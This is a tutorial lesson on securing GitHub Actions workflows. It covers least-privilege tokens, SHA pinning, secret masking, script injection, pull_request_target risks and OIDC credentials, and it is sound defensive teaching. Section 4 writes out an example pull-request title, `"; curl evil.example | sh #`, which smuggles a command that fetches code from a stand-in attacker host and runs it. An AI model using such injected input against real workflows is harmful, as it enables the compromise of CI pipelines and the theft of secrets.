# Lesson 07 · Security

**Workflow:** [`.github/workflows/07-security.yml`](../.github/workflows/07-security.yml)

A workflow runs code with a token for your repository and access to your secrets. Attackers target CI
because one compromised workflow can publish malicious releases. Six habits keep that risk small.

## 1. Least-privilege `GITHUB_TOKEN`

GitHub creates a token for every job and revokes it when the job ends. Its permissions come from the
`permissions:` key. The course sets the workflow default to nothing (`permissions: {}`) and grants each
job only what it needs:

```yaml
permissions:
  contents: read      # read the code
  packages: write     # push to GHCR (lesson 08 only)
  id-token: write     # request an OIDC token (below)
```

The `token-permissions` job proves it: listing commits works, creating an issue fails because
`issues: write` was not granted. Also set the repository default to read-only under
Settings > Actions > General > Workflow permissions.

## 2. Pin actions to a commit SHA

`uses: some/action@v4` follows a tag the action's owner can move, so a compromised account could point
it at malicious code. A full commit SHA cannot change:

```yaml
uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
```

The comment keeps the version readable, and Dependabot (`.github/dependabot.yml`) updates both.

## 3. Secrets through environment variables, masked in logs

Store secrets under Settings > Secrets and variables > Actions; read them with
`${{ secrets.NAME }}`, passed to commands through `env:`. GitHub replaces their values with `***` in
logs. For values that are secret but not stored as secrets, such as a generated password, use
`echo "::add-mask::$value"` before printing anything.

## 4. Never paste untrusted input into a script

Pull-request titles, branch names and commit messages are written by other people. This is unsafe:

```yaml
run: echo "${{ github.event.pull_request.title }}"   # the title becomes part of the script
```

A title such as `"; curl evil.example | sh #` would run as a command. Pass it through an environment
variable so the shell treats it as data:

```yaml
env:
  TITLE: ${{ github.event.pull_request.title }}
run: printf 'Received: %s\n' "$TITLE"
```

## 5. Be careful with `pull_request_target`

`pull_request_target` runs with the base repository's secrets and a write token, even for pull requests
from forks. Never check out and run the pull request's code in such a workflow. Plain `pull_request`
gives fork pull requests a read-only token and no secrets, which is safe by default.

## 6. Short-lived cloud credentials with OIDC

Instead of storing a long-lived cloud key as a secret, a job with `id-token: write` can request an OpenID
Connect token: a JSON Web Token signed by GitHub, valid for minutes, stating which repository, branch
and workflow is running. AWS, Azure and Google Cloud can be configured to trust such tokens and return
temporary credentials. The `oidc` job requests a token and decodes its claims (never the token itself):

```json
{ "iss": "https://token.actions.githubusercontent.com",
  "sub": "repo:Gael-Majestic/github-actions-cicd-course:ref:refs/heads/main",
  "repository": "Gael-Majestic/github-actions-cicd-course", "ref": "refs/heads/main", ... }
```

A cloud role's trust policy can require, for example, `sub` to equal the main branch of this repository,
so no other repository or branch can assume the role.

## Official documentation

- [Security hardening for GitHub Actions](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions)
- [Automatic token authentication](https://docs.github.com/en/actions/security-for-github-actions/security-guides/automatic-token-authentication)
- [Using secrets](https://docs.github.com/en/actions/security-for-github-actions/security-guides/using-secrets-in-github-actions)
- [About security hardening with OpenID Connect](https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/about-security-hardening-with-openid-connect)
- [Keeping your actions up to date with Dependabot](https://docs.github.com/en/code-security/dependabot/working-with-dependabot/keeping-your-actions-up-to-date-with-dependabot)
